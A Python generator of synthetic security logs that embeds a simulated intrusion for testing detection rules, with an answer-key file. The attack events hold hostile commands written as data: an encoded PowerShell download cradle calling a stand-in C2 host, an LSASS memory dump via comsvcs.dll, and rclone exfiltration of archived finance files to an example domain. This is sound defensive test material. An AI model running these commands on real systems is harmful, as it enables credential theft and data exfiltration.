"""Seeded synthetic security-log generator.

Produces four raw log files in realistic vendor-like formats:

    auth.jsonl      Windows Security events (4624/4625/4634/4672)
    process.jsonl   Sysmon Event ID 1 (process creation)
    network.csv     Perimeter/internal firewall session log
    dns.jsonl       DNS resolver query log

Roughly 2,000 events of ordinary business activity over two workdays, with
one complete, internally consistent intrusion embedded in day two:

    phishing .docm -> encoded PowerShell -> implant -> C2 beaconing ->
    discovery + password spray -> LSASS dump -> admin credential use ->
    lateral movement -> staging -> exfiltration

Every attack stage shares concrete identifiers (user, host, IP, process
GUID) with the stage before it, so the chain can be reconstructed purely
by graph traversal.

A handful of deliberately malformed records are injected so the parsers'
error handling is exercised on every run.

Alongside the logs, ``attack_ground_truth.json`` records which event IDs
belong to which stage. It is an ANSWER KEY for tests and evaluation only;
it is never loaded into the graph and detections never read it.

All external infrastructure uses reserved documentation ranges
(RFC 5737 IPs, RFC 2606 ``example.*`` domains) so no real system is named.
"""

from __future__ import annotations

import argparse
import base64
import csv
import io
import json
import random
import uuid
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

DEFAULT_SEED = 1337
DOMAIN = "CORP"
DAY1 = datetime(2026, 11, 23, tzinfo=timezone.utc)   # Monday
DAY2 = datetime(2026, 11, 24, tzinfo=timezone.utc)   # Tuesday (attack day)

# ---------------------------------------------------------------- environment

# Index i -> workstation WS-(i+1) at 10.10.1.(101+i). mlopez is index 13 -> WS-014 / 10.10.1.114.
USERS = [
    "akim", "bwilson", "jchen", "cnguyen", "dgarcia", "eokafor", "fmuller", "gsantos",
    "hyamamoto", "iivanova", "jbrown", "kdubois", "lrossi", "mlopez", "mahmed",
    "nlarsen", "oreyes", "pnovak", "qzhang", "rsingh", "sobrien", "tkowalski",
    "rpatel", "uokonkwo", "vmartin",
]
ADMINS = {"adm-jchen": "jchen", "adm-rpatel": "rpatel"}     # admin account -> owner
SERVICE_ACCOUNTS = ["svc-backup", "svc-sql"]

VICTIM_USER = "mlopez"
COMPROMISED_ADMIN = "adm-jchen"

SERVERS = {
    "DC-01": "10.10.0.10",
    "FS-01": "10.10.0.20",
    "SQL-01": "10.10.0.30",
}

C2_DOMAIN = "telemetry-sync.example.net"
C2_IP = "203.0.113.66"
EXFIL_DOMAIN = "files-drop.example.org"
EXFIL_IP = "198.51.100.23"

# Benign SaaS destinations (real names as DNS noise, documentation-range IPs).
SAAS = {
    "outlook.office365.com": "192.0.2.10",
    "login.microsoftonline.com": "192.0.2.11",
    "teams.microsoft.com": "192.0.2.12",
    "www.google.com": "192.0.2.20",
    "slack.com": "192.0.2.30",
    "github.com": "192.0.2.40",
    "windowsupdate.com": "192.0.2.50",
    "cdn.office.net": "192.0.2.13",
    "zoom.us": "192.0.2.60",
    "salesforce.com": "192.0.2.70",
}

APPS = [  # (image, typical command line suffix)
    (r"C:\Program Files\Google\Chrome\Application\chrome.exe", ""),
    (r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", ""),
    (r"C:\Users\{u}\AppData\Local\Microsoft\Teams\current\Teams.exe", ""),
    (r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE", r' "C:\Users\{u}\Documents\Q4_forecast.xlsx"'),
    (r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", r' "C:\Users\{u}\Documents\meeting_notes.docx"'),
    (r"C:\Program Files\Adobe\Acrobat DC\Acrobat\Acrobat.exe", r' "C:\Users\{u}\Downloads\policy.pdf"'),
    (r"C:\Windows\System32\notepad.exe", r' "C:\Users\{u}\Desktop\todo.txt"'),
]

EXPLORER = r"C:\Windows\explorer.exe"
USERINIT = r"C:\Windows\System32\userinit.exe"
SERVICES = r"C:\Windows\System32\services.exe"
CMD = r"C:\Windows\System32\cmd.exe"
POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
OUTLOOK = r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"
WINWORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"


def workstation_for(user: str, idx: int) -> tuple[str, str]:
    n = idx + 1
    return f"WS-{n:03d}", f"10.10.1.{100 + n}"


# ---------------------------------------------------------------- data classes


@dataclass
class RawEvent:
    source: str               # auth | process | network | dns
    ts: datetime
    record: dict[str, Any]
    stage: str | None = None  # attack stage key, or None for benign
    event_id: str = ""        # assigned after sorting


@dataclass
class Dataset:
    events: list[RawEvent] = field(default_factory=list)

    def add(self, source: str, ts: datetime, record: dict[str, Any], stage: str | None = None) -> RawEvent:
        ev = RawEvent(source, ts, record, stage)
        self.events.append(ev)
        return ev


# ---------------------------------------------------------------- generator


class Generator:
    def __init__(self, seed: int = DEFAULT_SEED):
        self.rng = random.Random(seed)
        self.ds = Dataset()
        self.ws = {u: workstation_for(u, i) for i, u in enumerate(USERS)}
        self.host_ip = {h: ip for h, ip in self.ws.values()} | dict(SERVERS)
        self._pid = 1000

    # ---- helpers --------------------------------------------------------------

    def guid(self) -> str:
        return "{" + str(uuid.UUID(int=self.rng.getrandbits(128), version=4)).upper() + "}"

    def pid(self) -> int:
        self._pid += self.ri(4, 400)
        return self._pid

    def ri(self, a: float, b: float) -> int:
        """randint that accepts float bounds such as 2e4 (Python 3.12+ rejects them)."""
        return self.rng.randint(int(a), int(b))

    def jitter(self, base: datetime, max_minutes: float) -> datetime:
        return base + timedelta(seconds=self.rng.uniform(0, max_minutes * 60))

    # ---- record builders (vendor-like field names) ---------------------------

    def auth(self, ts, event_code, host, user, ip, logon_type=None, status=None, stage=None):
        rec: dict[str, Any] = {
            "EventID": event_code,
            "TimeCreated": ts.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z",
            "Computer": f"{host}.corp.local",
            "TargetUserName": user,
            "TargetDomainName": DOMAIN,
            "IpAddress": ip or "-",
        }
        if logon_type is not None:
            rec["LogonType"] = logon_type
        if status:
            rec["Status"] = status
        return self.ds.add("auth", ts, rec, stage)

    def proc(self, ts, host, user, image, cmdline, parent_guid, parent_image, guid=None, stage=None):
        guid = guid or self.guid()
        rec = {
            "EventID": 1,
            "UtcTime": ts.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3],
            "Computer": f"{host}.corp.local",
            "User": (user if "\\" in user else f"{DOMAIN}\\{user}") if user else None,
            "ProcessGuid": guid,
            "ProcessId": self.pid(),
            "Image": image,
            "CommandLine": f'"{image}"{cmdline}',
            "ParentProcessGuid": parent_guid,
            "ParentImage": parent_image,
            "Hashes": "SHA256=" + "%064X" % self.rng.getrandbits(256),
        }
        if rec["User"] is None:
            del rec["User"]
        self.ds.add("process", ts, rec, stage)
        return guid

    def net(self, ts, host, src_ip, dst_ip, dst_port, bytes_out, bytes_in, app="ssl", action="allow", stage=None):
        rec = {
            "timestamp": ts.strftime("%Y-%m-%dT%H:%M:%SZ"),
            "src_host": host,
            "src_ip": src_ip,
            "src_port": self.ri(49152, 65535),
            "dst_ip": dst_ip,
            "dst_port": dst_port,
            "protocol": "tcp",
            "bytes_out": int(bytes_out),
            "bytes_in": int(bytes_in),
            "action": action,
            "app": app,
        }
        return self.ds.add("network", ts, rec, stage)

    def dns(self, ts, host, ip, query, answers, rcode="NOERROR", qtype="A", stage=None):
        rec = {
            "timestamp": ts.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z",
            "client_host": host,
            "client_ip": ip,
            "query": query,
            "qtype": qtype,
            "rcode": rcode,
            "answers": answers,
        }
        return self.ds.add("dns", ts, rec, stage)

    # ---- benign activity ------------------------------------------------------

    def benign_day(self, day: datetime) -> None:
        rng = self.rng
        for user in USERS:
            host, ip = self.ws[user]
            start = day + timedelta(hours=7, minutes=30) + timedelta(minutes=rng.uniform(0, 110))
            end = day + timedelta(hours=16, minutes=30) + timedelta(minutes=rng.uniform(0, 120))

            # Occasional typo before logon.
            if rng.random() < 0.12:
                self.auth(start - timedelta(seconds=rng.uniform(5, 40)), 4625, host, user, None, 2, "0xC000006A")
            self.auth(start, 4624, host, user, None, logon_type=2)

            # Logon session processes.
            userinit = self.proc(start + timedelta(seconds=2), host, user, USERINIT, "", self.guid(), r"C:\Windows\System32\winlogon.exe")
            explorer = self.proc(start + timedelta(seconds=4), host, user, EXPLORER, "", userinit, USERINIT)
            for _ in range(self.ri(4, 7)):
                image, args = rng.choice(APPS)
                image = image.format(u=user)
                t = self.jitter(start + timedelta(minutes=1), (end - start).total_seconds() / 60 - 5)
                self.proc(t, host, user, image, args.format(u=user), explorer, EXPLORER)

            # Workstation unlocks.
            for _ in range(self.ri(1, 2)):
                self.auth(self.jitter(start + timedelta(hours=1), 360), 4624, host, user, None, logon_type=7)

            # File server + DC access from the workstation.
            for _ in range(self.ri(1, 3)):
                t = self.jitter(start, (end - start).total_seconds() / 60)
                self.auth(t, 4624, "FS-01", user, ip, logon_type=3)
                self.net(t - timedelta(seconds=1), host, ip, SERVERS["FS-01"], 445, self.ri(2e4, 4e6), self.ri(5e4, 9e6), app="smb")
            t = start + timedelta(seconds=10)
            self.net(t, host, ip, SERVERS["DC-01"], 88, self.ri(1500, 4000), self.ri(1500, 5000), app="kerberos")
            self.net(t + timedelta(seconds=1), host, ip, SERVERS["DC-01"], 389, self.ri(2e3, 9e3), self.ri(5e3, 4e4), app="ldap")

            # DNS + web traffic.
            for _ in range(self.ri(8, 12)):
                domain = rng.choice(list(SAAS))
                t = self.jitter(start, (end - start).total_seconds() / 60)
                self.dns(t, host, ip, domain, [SAAS[domain]])
                if rng.random() < 0.85:
                    self.net(t + timedelta(seconds=rng.uniform(0.05, 1)), host, ip, SAAS[domain], 443,
                             self.ri(2e3, 6e5), self.ri(2e4, 8e6))
            for name in ("fs-01.corp.local", "dc-01.corp.local"):
                self.dns(start + timedelta(seconds=rng.uniform(1, 30)), host, ip, name,
                         [SERVERS[name.split(".")[0].upper()]])
            # Occasional NXDOMAIN typo.
            if rng.random() < 0.2:
                self.dns(self.jitter(start, 300), host, ip, "outlok.office365.com", [], rcode="NXDOMAIN")

            self.auth(end, 4634, host, user, None, logon_type=2)

        # IT admins doing legitimate admin work from their OWN workstations.
        for admin, owner in ADMINS.items():
            host, ip = self.ws[owner]
            for server in rng.sample(list(SERVERS), 2):
                t = day + timedelta(hours=rng.uniform(9, 16))
                self.auth(t, 4624, server, admin, ip, logon_type=3)
                self.auth(t + timedelta(seconds=1), 4672, server, admin, ip)
                self.net(t - timedelta(seconds=1), host, ip, SERVERS[server], 3389, self.ri(1e5, 2e6), self.ri(1e6, 2e7), app="rdp")
            ps = self.proc(day + timedelta(hours=rng.uniform(9, 16)), host, owner, POWERSHELL,
                           " -File C:\\IT\\scripts\\patch_report.ps1", self.guid(), EXPLORER)
            self.proc(day + timedelta(hours=rng.uniform(9, 16)), host, owner, CMD, " /c ipconfig /all", ps, POWERSHELL)

        # Server-side service activity.
        t = day + timedelta(hours=2)
        self.auth(t, 4624, "SQL-01", "svc-backup", None, logon_type=5)
        self.auth(t, 4624, "FS-01", "svc-backup", SERVERS["SQL-01"], logon_type=3)
        self.net(t + timedelta(seconds=5), "SQL-01", SERVERS["SQL-01"], SERVERS["FS-01"], 445,
                 self.ri(4.5e9, 5.5e9), self.ri(1e5, 5e5), app="smb")
        for h in SERVERS:
            for hour in (3, 15):
                tt = day + timedelta(hours=hour, minutes=rng.uniform(0, 50))
                self.dns(tt, h, SERVERS[h], "windowsupdate.com", [SAAS["windowsupdate.com"]])
                self.net(tt + timedelta(seconds=1), h, SERVERS[h], SAAS["windowsupdate.com"], 443,
                         self.ri(5e3, 3e4), self.ri(1e6, 5e7))
        self.auth(day + timedelta(hours=6), 4624, "SQL-01", "svc-sql", None, logon_type=5)

    def support_session(self) -> None:
        """Day 1: IT admin logs on interactively to the victim's PC to fix a printer.

        This is benign, but it is WHY adm-jchen's credentials are cached on
        WS-014 for the attacker to dump on day 2.
        """
        host, _ = self.ws[VICTIM_USER]
        _, admin_ip = self.ws["jchen"]
        t = DAY1 + timedelta(hours=14, minutes=5)
        self.auth(t, 4624, host, COMPROMISED_ADMIN, admin_ip, logon_type=10, stage="precondition_cached_credentials")
        self.auth(t + timedelta(seconds=1), 4672, host, COMPROMISED_ADMIN, admin_ip, stage="precondition_cached_credentials")
        self.auth(t + timedelta(minutes=22), 4634, host, COMPROMISED_ADMIN, admin_ip, logon_type=10, stage="precondition_cached_credentials")

    # ---- the intrusion --------------------------------------------------------

    def attack(self) -> None:
        rng = self.rng
        user = VICTIM_USER
        host, ip = self.ws[user]
        t0 = DAY2 + timedelta(hours=9, minutes=12, seconds=41)

        # Stage 1: phishing attachment opened from Outlook.
        outlook = self.proc(t0 - timedelta(minutes=70), host, user, OUTLOOK, "", self.guid(), EXPLORER)
        docm = rf"C:\Users\{user}\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\7Q2KD9LM\Invoice_Nov2026.docm"
        winword = self.proc(t0, host, user, WINWORD, f' /n "{docm}" /o ""', outlook, OUTLOOK, stage="initial_access")

        # Stage 2: macro launches encoded PowerShell download cradle.
        cradle = f"IEX (New-Object Net.WebClient).DownloadString('https://{C2_DOMAIN}/u/a.ps1')"
        enc = base64.b64encode(cradle.encode("utf-16-le")).decode()
        t = t0 + timedelta(seconds=9)
        ps = self.proc(t, host, user, POWERSHELL, f" -NoP -NonI -W Hidden -Enc {enc}", winword, WINWORD, stage="execution")
        self.dns(t + timedelta(seconds=1), host, ip, C2_DOMAIN, [C2_IP], stage="execution")
        self.net(t + timedelta(seconds=2), host, ip, C2_IP, 443, 1840, 412_331, stage="execution")

        # Stage 3: implant dropped and started.
        implant_path = rf"C:\Users\{user}\AppData\Local\Temp\updsvc.exe"
        t = t0 + timedelta(seconds=31)
        implant = self.proc(t, host, user, implant_path, "", ps, POWERSHELL, stage="execution")

        # Stage 4: C2 beaconing, ~5 min interval with jitter, until mid-afternoon.
        bt = t + timedelta(seconds=40)
        end = DAY2 + timedelta(hours=15, minutes=30)
        n = 0
        while bt < end:
            if n % 6 == 0:
                self.dns(bt - timedelta(seconds=1), host, ip, C2_DOMAIN, [C2_IP], stage="c2_beaconing")
            self.net(bt, host, ip, C2_IP, 443, self.ri(380, 620), self.ri(220, 900), stage="c2_beaconing")
            bt += timedelta(seconds=300 + rng.uniform(-45, 45))
            n += 1

        # Stage 5: discovery via cmd.exe children of the implant.
        t = DAY2 + timedelta(hours=10, minutes=2)
        for i, cmd in enumerate(['whoami /all', 'net group "Domain Admins" /domain', 'nltest /dclist:corp.local']):
            self.proc(t + timedelta(seconds=20 * i), host, user, CMD, f" /c {cmd}", implant, implant_path, stage="discovery")

        # Stage 6: password spray from the victim's IP against the DC.
        t = DAY2 + timedelta(hours=10, minutes=5)
        sprayed = [COMPROMISED_ADMIN, "adm-rpatel", "svc-sql", "svc-backup", "jbrown", "akim", "administrator"]
        for i in range(14):
            target = sprayed[i % len(sprayed)]
            self.auth(t + timedelta(seconds=17 * i + rng.uniform(0, 3)), 4625, "DC-01", target, ip,
                      logon_type=3, status="0xC000006A", stage="credential_access")

        # Stage 7: LSASS memory dump with comsvcs.dll (cached admin creds from day 1).
        t = DAY2 + timedelta(hours=10, minutes=20)
        self.proc(t, host, user, r"C:\Windows\System32\rundll32.exe",
                  r" C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Users\Public\lsass.dmp full",
                  implant, implant_path, stage="credential_access")

        # Stage 8: dumped admin credential used from the victim's IP.
        t = DAY2 + timedelta(hours=10, minutes=24)
        self.auth(t, 4624, "DC-01", COMPROMISED_ADMIN, ip, logon_type=3, stage="credential_access")
        self.auth(t + timedelta(seconds=1), 4672, "DC-01", COMPROMISED_ADMIN, ip, stage="credential_access")

        # Stage 9: lateral movement (PsExec-style) to servers.
        lateral = [
            ("FS-01", DAY2 + timedelta(hours=10, minutes=31), 'dir \\\\FS-01\\Finance'),
            ("SQL-01", DAY2 + timedelta(hours=10, minutes=44), 'sqlcmd -Q "SELECT name FROM sys.databases"'),
            ("DC-01", DAY2 + timedelta(hours=10, minutes=52), "nltest /domain_trusts"),
        ]
        fs_cmd_guid = None
        for server, lt, cmd in lateral:
            sip = SERVERS[server]
            self.dns(lt - timedelta(seconds=2), host, ip, f"{server.lower()}.corp.local", [sip], stage="lateral_movement")
            self.net(lt - timedelta(seconds=1), host, ip, sip, 445, self.ri(3e5, 6e5), self.ri(2e4, 6e4), app="smb", stage="lateral_movement")
            self.auth(lt, 4624, server, COMPROMISED_ADMIN, ip, logon_type=3, stage="lateral_movement")
            self.auth(lt + timedelta(seconds=1), 4672, server, COMPROMISED_ADMIN, ip, stage="lateral_movement")
            svc = self.proc(lt + timedelta(seconds=3), server, "NT AUTHORITY\\SYSTEM", r"C:\Windows\PSEXESVC.exe", "",
                            self.guid(), SERVICES, stage="lateral_movement")
            g = self.proc(lt + timedelta(seconds=5), server, COMPROMISED_ADMIN, CMD, f" /c {cmd}", svc,
                          r"C:\Windows\PSEXESVC.exe", stage="lateral_movement")
            if server == "FS-01":
                fs_cmd_guid = g

        # Stage 10: staging on the file server.
        t = DAY2 + timedelta(hours=11, minutes=30)
        self.proc(t, "FS-01", COMPROMISED_ADMIN, r"C:\ProgramData\7z.exe",
                  r" a -mhe=on -pInv0ice! C:\ProgramData\fin_q4.7z D:\Shares\Finance\*",
                  fs_cmd_guid, CMD, stage="collection")

        # Stage 11: exfiltration with rclone to an external host.
        t = DAY2 + timedelta(hours=12, minutes=4)
        fs_ip = SERVERS["FS-01"]
        self.proc(t, "FS-01", COMPROMISED_ADMIN, r"C:\ProgramData\rclone.exe",
                  rf" copy C:\ProgramData\fin_q4.7z remote:{EXFIL_DOMAIN}/drop --transfers 4",
                  fs_cmd_guid, CMD, stage="exfiltration")
        self.dns(t + timedelta(seconds=1), "FS-01", fs_ip, EXFIL_DOMAIN, [EXFIL_IP], stage="exfiltration")
        for i in range(6):
            self.net(t + timedelta(seconds=2 + 150 * i), "FS-01", fs_ip, EXFIL_IP, 443,
                     self.ri(3.0e8, 4.5e8), self.ri(2e5, 6e5), stage="exfiltration")

    # ---- assembly -------------------------------------------------------------

    def build(self, include_attack: bool = True) -> Dataset:
        self.benign_day(DAY1)
        self.support_session()
        self.benign_day(DAY2)
        if include_attack:
            self.attack()
        prefixes = {"auth": "AUTH", "process": "PROC", "network": "NET", "dns": "DNS"}
        counters = {k: 0 for k in prefixes}
        for ev in sorted(self.ds.events, key=lambda e: (e.ts, e.source)):
            counters[ev.source] += 1
            ev.event_id = f"{prefixes[ev.source]}-{counters[ev.source]:06d}"
            key = {"auth": "RecordID", "process": "RecordID", "network": "session_id", "dns": "query_id"}[ev.source]
            ev.record = {key: counters[ev.source], **ev.record}
        self.ds.events.sort(key=lambda e: (e.ts, e.source))
        return self.ds


# ---------------------------------------------------------------- writing


NETWORK_COLUMNS = ["session_id", "timestamp", "src_host", "src_ip", "src_port", "dst_ip", "dst_port",
                   "protocol", "bytes_out", "bytes_in", "action", "app"]

# Deliberately malformed records: (source, insert-after-line, raw text, reason).
MALFORMED = [
    ("auth", 40, '{"EventID": 4624, "TimeCreated": "2026-11-23T08:1', "truncated JSON"),
    ("auth", 200, json.dumps({"RecordID": 990001, "EventID": 4624, "Computer": "WS-005.corp.local",
                              "TargetUserName": "akim"}), "missing timestamp"),
    ("auth", 410, json.dumps({"RecordID": 990002, "EventID": 4625, "TimeCreated": "2026-11-23T11:02:03Z",
                              "Computer": "", "TargetUserName": "jbrown", "IpAddress": "-"}), "empty host"),
    ("process", 60, "\x00\x00<<binary garbage>>\x00", "not JSON"),
    ("process", 300, json.dumps({"RecordID": 990003, "EventID": 1, "UtcTime": "2026-11-31 25:61:00.000",
                                 "Computer": "WS-002.corp.local", "Image": "C:\\Windows\\notepad.exe",
                                 "ProcessGuid": "{BAD}"}), "invalid timestamp"),
    ("process", 450, json.dumps({"RecordID": 990004, "EventID": 1, "UtcTime": "2026-11-24 13:00:00.000",
                                 "Computer": "WS-003.corp.local", "Image": "C:\\Windows\\notepad.exe"}),
     "missing ProcessGuid"),
    ("network", 100, "990005,2026-11-23T10:00:00Z,WS-001,10.10.1.101,51515", "wrong column count"),
    ("network", 500, "990006,2026-11-23T12:00:00Z,WS-004,10.10.1.104,50000,192.0.2.10,443,tcp,lots,12,allow,ssl",
     "non-numeric bytes_out"),
    ("dns", 80, json.dumps([1, 2, 3]), "JSON array, not object"),
    ("dns", 350, json.dumps({"query_id": 990007, "timestamp": "2026-11-23T14:00:00Z", "client_host": "WS-009",
                             "client_ip": "10.10.1.109", "qtype": "A"}), "missing query"),
]


def _render(ds: Dataset) -> dict[str, list[str]]:
    lines: dict[str, list[str]] = {"auth": [], "process": [], "network": [], "dns": []}
    for ev in ds.events:
        if ev.source == "network":
            buf = io.StringIO()
            csv.writer(buf, lineterminator="").writerow([ev.record[c] for c in NETWORK_COLUMNS])
            lines["network"].append(buf.getvalue())
        else:
            lines[ev.source].append(json.dumps(ev.record, separators=(", ", ": ")))
    return lines


def generate(out_dir: str | Path, seed: int = DEFAULT_SEED, include_attack: bool = True) -> dict[str, Any]:
    """Generate the dataset into ``out_dir`` and return its manifest.

    ``include_attack=False`` produces the same benign baseline with no
    intrusion: the control dataset used to prove rules stay quiet.
    """
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    ds = Generator(seed).build(include_attack=include_attack)
    lines = _render(ds)

    # Inject malformed records and one exact duplicate (re-delivered DNS line).
    for source, after, text, _reason in sorted(MALFORMED, key=lambda m: -m[1]):
        lines[source].insert(min(after, len(lines[source])), text)
    mid = len(lines["dns"]) // 2
    lines["dns"].insert(mid + 1, lines["dns"][mid])
    lines["auth"].insert(120, "")  # blank line: silently skipped, not an error

    files = {"auth": "auth.jsonl", "process": "process.jsonl", "network": "network.csv", "dns": "dns.jsonl"}
    for source, name in files.items():
        body = lines[source]
        if source == "network":
            body = [",".join(NETWORK_COLUMNS)] + body
        (out / name).write_text("\n".join(body) + "\n", encoding="utf-8", newline="\n")

    stages: dict[str, dict[str, Any]] = {}
    for ev in ds.events:
        if ev.stage:
            st = stages.setdefault(ev.stage, {"event_ids": [], "first_seen": ev.ts.isoformat()})
            st["event_ids"].append(ev.event_id)
    ground_truth = {
        "_note": "ANSWER KEY for tests/evaluation only. Never loaded into the graph; detections must not read it.",
        "victim_user": VICTIM_USER,
        "victim_host": workstation_for(VICTIM_USER, USERS.index(VICTIM_USER))[0],
        "victim_ip": workstation_for(VICTIM_USER, USERS.index(VICTIM_USER))[1],
        "compromised_admin": COMPROMISED_ADMIN,
        "c2": {"domain": C2_DOMAIN, "ip": C2_IP},
        "exfil": {"domain": EXFIL_DOMAIN, "ip": EXFIL_IP, "host": "FS-01"},
        "lateral_targets": ["DC-01", "FS-01", "SQL-01"],
        "stages": stages,
    }
    (out / "attack_ground_truth.json").write_text(json.dumps(ground_truth, indent=2), encoding="utf-8")

    by_source: dict[str, int] = {}
    for ev in ds.events:
        by_source[ev.source] = by_source.get(ev.source, 0) + 1
    manifest = {
        "seed": seed,
        "include_attack": include_attack,
        "files": files,
        "valid_events": len(ds.events),
        "valid_by_source": by_source,
        "attack_events": sum(1 for e in ds.events if e.stage and not e.stage.startswith("precondition")),
        "malformed_injected": [{"source": s, "reason": r} for s, _, _, r in MALFORMED],
        "duplicate_lines_injected": 1,
        "blank_lines_injected": 1,
        "time_range": [ds.events[0].ts.isoformat(), ds.events[-1].ts.isoformat()],
    }
    (out / "manifest.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")
    return manifest


def main() -> None:
    parser = argparse.ArgumentParser(description="Generate the ThreatGraph synthetic dataset.")
    parser.add_argument("--out", default=str(Path(__file__).resolve().parents[2] / "data" / "sample_logs"))
    parser.add_argument("--seed", type=int, default=DEFAULT_SEED)
    args = parser.parse_args()
    manifest = generate(args.out, args.seed)
    print(json.dumps(manifest, indent=2))


if __name__ == "__main__":
    main()
